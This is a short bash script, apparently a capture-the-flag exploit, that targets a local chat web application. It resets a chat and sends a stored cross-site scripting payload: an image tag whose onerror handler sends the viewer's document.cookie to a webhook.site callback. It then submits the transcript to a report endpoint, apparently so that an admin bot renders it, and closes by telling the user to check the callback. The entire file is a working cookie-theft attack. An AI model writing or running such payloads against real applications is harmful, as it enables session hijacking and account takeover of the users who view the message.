#!/bin/bash
set -euo pipefail

BASE_URL="http://127.0.0.1:5000"
CALLBACK_URL="${CALLBACK_URL:-https://webhook.site/002cc33d-abad-4b6b-a2f7-73d289546af6}"

echo "[*] Reset chat..."
RESET_RESP="$(curl -sS -X POST "${BASE_URL}/api/chat/reset")"

CHAT_ID="$(python3 - <<'PY' "$RESET_RESP"
import json, sys
print(json.loads(sys.argv[1])["chat_id"])
PY
)"

echo "[*] chat_id = ${CHAT_ID}"

PAYLOAD="$(python3 - <<'PY' "$CALLBACK_URL"
import json, sys
cb = sys.argv[1].rstrip("/")
payload = f"""<img src=x onerror="new Image().src='{cb}/?c='+encodeURIComponent(document.cookie)">"""
print(json.dumps(payload))
PY
)"

echo "[*] Send payload..."
curl -sS -X POST "${BASE_URL}/api/chat/send" \
  -H 'Content-Type: application/json' \
  --data-binary "$(python3 - <<'PY' "$CHAT_ID" "$PAYLOAD"
import json, sys
chat_id = sys.argv[1]
payload = json.loads(sys.argv[2])
print(json.dumps({
    "chat_id": chat_id,
    "message": payload
}))
PY
)"

echo
echo "[*] Report transcript..."
curl -sS -X POST "${BASE_URL}/api/report" \
  -H 'Content-Type: application/json' \
  --data-binary "$(python3 - <<'PY' "$CHAT_ID"
import json, sys
print(json.dumps({"chat_id": sys.argv[1]}))
PY
)"

echo
echo "[*] Done. Check your callback endpoint."
